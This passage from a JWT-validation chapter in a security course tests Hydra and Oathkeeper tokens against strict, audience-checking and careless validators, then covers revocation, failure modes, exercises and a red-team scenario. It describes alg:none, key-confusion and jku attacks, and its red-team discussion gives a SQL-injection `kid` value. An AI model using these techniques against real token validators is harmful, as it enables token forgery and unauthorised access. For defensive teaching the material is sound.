echo "access token header: $(hdr "$AT" | sed -E 's/"kid":"[^"]*"/"kid":"…"/')  aud: $(aud "$AT")"
echo "ID token header:     $(hdr "$IDT" | sed -E 's/"kid":"[^"]*"/"kid":"…"/')  aud: $(aud "$IDT" | sed "s/$ID/<client_id>/")"
echo "JWKS keys published: $(curl -s $PUB/.well-known/jwks.json | j '["keys"].__len__()')"
echo
echo "| Validator policy | Token | Result |"
echo "|---|---|---|"
./bin/hydracheck $PUB/ $PUB/.well-known/jwks.json $API "$AT" "$IDT" | sed "s/$ID/<client_id>/g"
echo
echo "== Revoke the access token at Hydra, then check again"
curl -s -o /dev/null -w "POST /oauth2/revoke -> HTTP %{http_code}\n" -u "$ID:$SECRET" -d "token=$AT" $PUB/oauth2/revoke
echo "introspection: active=$(curl -s -d "token=$AT" $ADM/admin/oauth2/introspect | j '["active"]')"
echo "local Hydra-aware validator: $(./bin/hydracheck $PUB/ $PUB/.well-known/jwks.json $API "$AT" "$IDT" | grep 'Hydra-aware' | grep 'access token' | awk -F'|' '{print $4}')"
kill $HPID; wait $HPID 2>/dev/null; rm -f "$JAR"
```

Output (Hydra v26.2.0 built from source, Go 1.27.4, `github.com/golang-jwt/jwt/v5` v5.3.1, captured 2026-11-29; two consecutive runs produced identical output):

```text
== Tokens from one Hydra v26.2.0 login (authorization code + PKCE, strategies.access_token: jwt)
access token header: {"alg":"RS256","kid":"…","typ":"JWT"}  aud: ['https://api.example.com']
ID token header:     {"alg":"RS256","kid":"…","typ":"JWT"}  aud: ['<client_id>']
JWKS keys published: 2

| Validator policy | Token | Result |
|---|---|---|
| strict RFC 9068 (typ at+jwt, aud) | Hydra JWT access token | reject: token is unverifiable: error while executing keyfunc: typ "JWT" is not at+jwt |
| strict RFC 9068 (typ at+jwt, aud) | Hydra ID token | reject: token is unverifiable: error while executing keyfunc: typ "JWT" is not at+jwt |
| Hydra-aware (any typ, aud) | Hydra JWT access token | ACCEPT |
| Hydra-aware (any typ, aud) | Hydra ID token | reject: token has invalid claims: token has invalid audience |
| careless (any typ, no aud check) | Hydra JWT access token | ACCEPT |
| careless (any typ, no aud check) | Hydra ID token | ACCEPT |

== Revoke the access token at Hydra, then check again
POST /oauth2/revoke -> HTTP 200
introspection: active=False
local Hydra-aware validator:  ACCEPT 
```

What this shows:

- **Both tokens carry `typ: JWT`** and are signed with keys from the same published JWKS (two keys: one key set for access tokens, one for ID tokens). Nothing in the JWKS says which key is for which kind of token; RFC 9068 §4 notes "This specification does not provide a mechanism for identifying a specific key as the one used to sign JWT access tokens".
- **Strict RFC 9068 validators reject Hydra's JWT access tokens.** Any resource server or gateway configured to require `at+jwt` will refuse them. Check your library's defaults before switching Hydra to JWT access tokens.
- **The audience is what separates the two kinds of token.** The access token's `aud` is the API (`https://api.example.com`, granted at consent); the ID token's `aud` is the client ID. The Hydra-aware policy rejected the ID token on `aud`. The careless policy, which verified signature, issuer and expiry but not audience, **accepted the ID token as if it were an access token**. That is cross-JWT confusion against a real issuer, and the only thing preventing it is an audience check.
- **Revocation does not reach local validators.** After `POST /oauth2/revoke`, Hydra's introspection endpoint reported `active=False`, and the local validator still accepted the token, because nothing in the token changed. See the last section.

> [!danger] Production-critical
> If you use Hydra's JWT access tokens, every resource server must require `aud` to contain its own identifier. Without a `typ: at+jwt` distinction, `aud` is the only claim that stops a Hydra ID token from being accepted as an access token.

> [!question] Verify against current documentation
> Hydra may adopt `typ: at+jwt` for JWT access tokens in a later version. Decode a token from the version you run before configuring validators either way.

### Oathkeeper's `jwt` authenticator

Oathkeeper, Ory's identity and access proxy ([[01 - What Oathkeeper Is]]), validates JWTs in its `jwt` authenticator. From the v26.2.0 source (`pipeline/authn/authenticator_jwt.go`, `credentials/verifier_default.go`, using `github.com/golang-jwt/jwt/v5` v5.3.0):

| Check | Oathkeeper v26.2.0 behaviour |
|---|---|
| Algorithm | Allow-list from `allowed_algorithms`; defaults to `RS256` when unset; checked before key lookup |
| `kid` | Required ("The JSON Web Token must contain a kid header value but did not.") |
| Key source | Only the configured `jwks_urls`; `jku`, `x5u` and embedded `jwk` headers are not used |
| Key type | Must match the algorithm family (an RSA key for RS256 and PS256, an elliptic-curve (EC) key for ES256, a symmetric key for HS256) |
| `iss` | Checked only if `trusted_issuers` is set |
| `aud` | Checked only if `target_audience` is set |
| `exp` | Checked if present; **not required** (the verifier passes only `jwt.WithIssuedAt()`, and golang-jwt documents "By default exp claim is optional") |
| `iat` | Checked (`WithIssuedAt`) |
| Scope | Checked against `required_scope` with the configured `scope_strategy` |
| `typ` | Not checked |

The algorithm and key handling are sound: `alg: none`, key confusion, `kid` injection and `jku` attacks have no foothold. But the claim checks are opt-in. An Oathkeeper rule with `jwks_urls` pointing at Hydra and no `trusted_issuers` or `target_audience` accepts any token signed by any key in that JWKS, including Hydra ID tokens, for every API behind that rule. Always set both, per rule, in [[02 - Oathkeeper Rules]].

## Why a JWT cannot be revoked by itself

A JWT is valid wherever its signature verifies and its claims pass. Nothing in that check asks the issuer anything, so nothing the issuer does afterwards (revoke, log out, disable the user, rotate the user's password) changes the outcome. The Hydra demo showed it: revoked at the authorization server, still accepted by a local validator. The options, all of which reintroduce server-side state:

- **Short lifetimes.** Accept that revocation takes effect at `exp`; make `exp` minutes away. Pair with refresh tokens that *can* be revoked ([[05 - Refresh Tokens and Rotation]]).
- **Introspection.** Ask the authorization server on each request (or with a short cache): `active=False` after revocation. That is what opaque tokens force you to do ([[10 - Tokens vs Sessions]]).
- **Deny-lists by `jti`.** Keep revoked IDs until their `exp`. OWASP's JWT cheat sheet warns to key the list on `jti` and `iss`, because "Using the raw JWT or a secure hash of the JWT (`SHA-256(token)`) as the denylist key is *not safe*" given signature malleability ([OWASP JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_Cheat_Sheet.html)).
- **Token status lists.** The token carries a pointer to a published, compressed list of revocation bits, which verifiers fetch and cache (an IETF draft, also described in the OWASP sheet).

> [!question] Verify against current documentation
> Token Status Lists (`draft-ietf-oauth-status-list`) were still a draft at the time of reading. Check its status and library support before depending on it.

## In the homelab

Where the capstone checks Kratos sessions at the gateway for browsers ([[10 - Tokens vs Sessions]]), those requests never carry a JWT. JWTs appear in three places, each with its own validator: Grafana validating Hydra ID tokens (only once `validate_id_token` and `jwk_set_url` are set, [[09 - Grafana and Airflow via OIDC]]; it must check that `aud` equals Grafana's client ID), any API protected by Oathkeeper's `jwt` authenticator (set `trusted_issuers` and `target_audience` on every rule), and Kratos tokenizer JWTs if used (validate with a distinct audience so they cannot be confused with Hydra tokens). Write the expected `iss`, `aud`, `alg` and JWKS URL for each into the capstone's configuration review.

## Failure modes

| Symptom | Likely cause |
|---|---|
| Forged tokens accepted | Validator dispatches on `alg` from the header, follows `jku`/`jwk`, or builds paths or queries from `kid` |
| A token for one API works on another | No `aud` check |
| ID tokens accepted by APIs | No `aud` check and no `typ` distinction (Hydra's tokens both use `typ: JWT`) |
| Tokens without `exp` work forever | Library checks `exp` only if present (golang-jwt v5 default, Oathkeeper `jwt` authenticator) |
| Valid Hydra JWT access tokens rejected by a new library | Strict RFC 9068 `typ: at+jwt` check |
| Valid tokens rejected right after issuance | Clock skew larger than the leeway; check NTP (network time synchronisation) on issuer and verifiers |
| Revoked user still has access | Local JWT validation without introspection, deny-list, or short `exp` |
| Requests from the API server to strange URLs | `jku` or `x5u` being followed: SSRF |

## Debugging

- **Read the header first**: `alg`, `kid`, `typ`, and any `jku`, `x5u` or `jwk` (which should make you suspicious immediately).
- **Check the validator's configuration, not just its code**: algorithm allow-list, issuer, audience, required claims, leeway, key source.
- **Write a negative test suite** like the demo's fourteen tokens and run it against every validator you deploy, including gateways. A validator you have only tested with good tokens is untested.
- **Compare with introspection**: for Hydra tokens, `POST /admin/oauth2/introspect` tells you what the issuer thinks; a mismatch with your validator is a revocation or configuration problem.
- **Check clocks**: `date -u` on both machines; `exp` and `nbf` failures at small offsets are skew.

## When to use what

| Situation | Approach |
|---|---|
| Any JWT validation | A maintained library with explicit algorithm allow-list, issuer, audience, required `exp`, and keys from configuration or discovery |
| Access tokens from an RFC 9068 issuer | Require `typ: at+jwt` |
| Access tokens from Hydra v26.2.0 | Accept `typ: JWT` but require `aud`, and keep ID tokens out by audience |
| Several token kinds from one issuer | Mutually exclusive rules: distinct `typ`, audience, required claims or keys |
| Immediate revocation needed | Opaque tokens with introspection, or JWTs plus introspection |
| Gateways (Oathkeeper) | Set `allowed_algorithms`, `trusted_issuers`, `target_audience` and `required_scope` on every rule |

## Key takeaways

- Every classic JWT attack is the validator trusting the token's header about how to verify the token.
- The receiver fixes the algorithm list, the issuer, the key source, the audience and the token type in its own configuration. The token only picks among trusted keys by `kid`.
- `alg: none`, RS256→HS256 confusion, `kid` injection, `jku`/`x5u`/`jwk` abuse all failed against a validator with an allow-list and its own keys, and all succeeded against the naive one.
- Require claims, don't just check them when present: golang-jwt v5 and Oathkeeper treat `exp` as optional by default.
- Hydra v26.2.0's access and ID tokens both carry `typ: JWT` and verify against one JWKS; only `aud` keeps an ID token from passing as an access token, as the careless policy demonstrated.
- Oathkeeper's `jwt` authenticator handles algorithms and keys safely but checks `iss` and `aud` only when configured.
- A JWT cannot be revoked by itself: Hydra said `active=False` and the local validator still accepted. Use short lifetimes, introspection or deny-lists.

## Common misconceptions

- **"Our library handles validation."** Libraries verify what you configure. Without an issuer and audience, most will accept any correctly signed token.
- **"`alg: none` is a historical bug."** The pattern (trusting header fields) keeps returning in new forms: case tricks, `kid` injection, embedded keys.
- **"Public keys are public, so key confusion cannot matter."** That is precisely why it works: the attacker has the "secret".
- **"If the signature is valid, the token is for us."** A valid signature says who issued it, not for whom or for what.
- **"Checking `exp` means expired tokens are rejected."** Only if a token without `exp` is also rejected.
- **"Revoking a token at the issuer stops it."** Only for receivers that ask the issuer.

## Self-check questions

1. Why is "the token says which algorithm to use" the root cause of both `alg: none` and key confusion, and what single rule prevents both?
2. In the demo, how did the naive validator end up verifying Mallory's `jku` token, and what second vulnerability did the same code path create?
3. Why did the naive validator reject the expired token but accept the token with no `exp`?
4. In the Hydra demo, which policy accepted the ID token, and which check would have stopped it?
5. What does Oathkeeper's `jwt` authenticator check by default, and which two settings must you add to every rule?
6. Why did the local validator still accept Hydra's access token after revocation, and what are three ways to make revocation effective?

> [!success]- Answers
> 1. Both attacks change `alg` in the header and rely on the validator using whatever algorithm it says: with `none` the validator skips verification; with `HS256` it uses the RSA public key as an HMAC secret. RFC 8725 §3.1's rule prevents both: the caller specifies the allowed algorithms, and each key is used with exactly one algorithm.
> 2. It downloaded the JWK Set from the URL in the token's `jku` header (Mallory's server), took the key with `kid: k1` from it, and verified her signature with her own key. Following the URL also lets an attacker make the server send requests to arbitrary addresses: server-side request forgery.
> 3. It checked `exp` only when the claim was present. A token without `exp` skipped the check entirely and was valid forever. Validators must require `exp`.
> 4. The careless policy, which verified signature, algorithm, issuer and expiry but not audience. An `aud` check requiring the API's identifier rejects it, because the ID token's audience is the client ID; a `typ: at+jwt` check would too, but Hydra's access tokens would then fail as well.
> 5. Algorithm against `allowed_algorithms` (default `RS256`), a required `kid`, keys only from `jwks_urls`, key type matching the algorithm, `iat`, `exp` if present, and scopes if configured. Add `trusted_issuers` and `target_audience` (and normally `required_scope`).
> 6. Local validation checks only the token and the issuer's public key, and neither changed when Hydra recorded the revocation. Effective revocation needs short access-token lifetimes with revocable refresh tokens, introspection at Hydra (`active=False`), or a `jti` deny-list (or a token status list) consulted by every validator.

## Exercises

1. Add an `x5u` attack to the demo: Mallory serves a self-signed certificate whose public key matches her private key, and the naive validator fetches and uses it. Confirm the correct validator rejects it without making any request.
2. Change the attacker's `alg: none` token to `alg: noNE` and add a naive deny-list check that compares `strings.EqualFold(alg, "none")` to reject, then a buggy one that checks `alg == "none"` case-sensitively while the code that picks the algorithm lowercases `alg` first. Reproduce the bypass described in the RFC 8725 revision.
3. Configure Oathkeeper's `jwt` authenticator in [[Lab 11 - Protecting an API with Oathkeeper]] against Hydra's JWKS without `target_audience`, and show that a Hydra ID token passes. Then add `target_audience` and `trusted_issuers` and show it fails.
4. Add a `jti` deny-list to `hydracheck` that is filled from Hydra's revocation (by introspecting on every request and caching negative results for 60 seconds). Measure how long revocation now takes to reach the validator.

## What changed in your mental model?

Before: JWT validation is "check the signature", and the attacks are old library bugs. After: validation is a configuration, owned by the receiver, that fixes issuer, algorithms, keys, audience, type and required claims, and the token can only select among things already trusted. Every attack in this chapter is a place where that ownership leaked to the token. And even a perfect validator cannot see revocation: that needs the issuer in the loop, which is a choice between short lifetimes and asking.

## Can you explain this to a teammate?

A teammate says "we verify the signature with the JWKS from Hydra, so we're fine". Using the careless-policy rows of the Hydra demo, explain in two minutes why a Hydra ID token gets into their API, and the one-line fix.

## Red-team this design

> An API gateway validates JWTs with a library call `parse(token, keyFromHeader)`, where `keyFromHeader` loads the key from `jku` if present, otherwise from the database row `SELECT key FROM keys WHERE kid = '<kid>'`. Accepted algorithms are "whatever the key supports". The gateway checks `exp` when present and forwards `sub` and `role` to backends. The same Hydra instance issues ID tokens to web apps and JWT access tokens to APIs, and the gateway is configured with Hydra's JWKS but no audience. Access tokens live for 12 hours, and logout calls Hydra's revocation endpoint.

What can go wrong?

> [!success]- Discussion
> - **`jku` followed:** Mallory hosts her own JWKS and signs anything; the gateway also becomes an SSRF tool that fetches internal URLs on her behalf.
> - **SQL built from `kid`:** injection (`kid: x' UNION SELECT 'attacker-secret`) lets Mallory choose the key, and with HMAC allowed, sign with it.
> - **"Whatever the key supports":** no algorithm allow-list, so key confusion and `none` are open, depending on the library.
> - **`exp` only when present:** tokens without `exp` never expire.
> - **No audience with one Hydra issuing ID and access tokens:** any ID token from any web app is accepted by every API, exactly the careless-policy result.
> - **12-hour access tokens plus revocation-at-logout:** the gateway never asks Hydra, so revoked tokens work for up to 12 hours.
> - **Fix:** algorithm allow-list (`RS256`), keys only from Hydra's JWKS by `kid` (no `jku`, no database lookups from token input), required `iss`, `aud` (per API), `exp` and `sub`, short access-token lifetimes or introspection, and a negative test suite in CI.

## Common interview and system-design question

*"How do you validate a JWT access token at a resource server?"* A strong answer lists the checks in order (structure, `typ`, `alg` against an allow-list, key from the issuer's JWKS by `kid`, signature, `iss`, `aud`, `exp` required with small leeway, `nbf`, `iat`, `sub`, scopes), and explains the attacks each prevents (`alg: none`, key confusion, `kid` injection, `jku`/`x5u`/`jwk` abuse, substitution). Strong candidates mention RFC 8725 and RFC 9068, explain that the receiver's configuration rather than the token decides how verification works, point out that libraries often treat `exp` and `aud` as optional, and address revocation (short lifetimes, introspection, deny-lists) without being asked.

## What to build next

Do [[Lab 03 - Naive JWT Validation and How It Fails]], which turns this demo into a guided exercise, and keep the fourteen-token suite as a test for every validator in the capstone. Then read [[14 - Access, ID and Refresh Tokens]], which separates the token kinds this chapter showed being confused.

**Next:** [[14 - Access, ID and Refresh Tokens]]
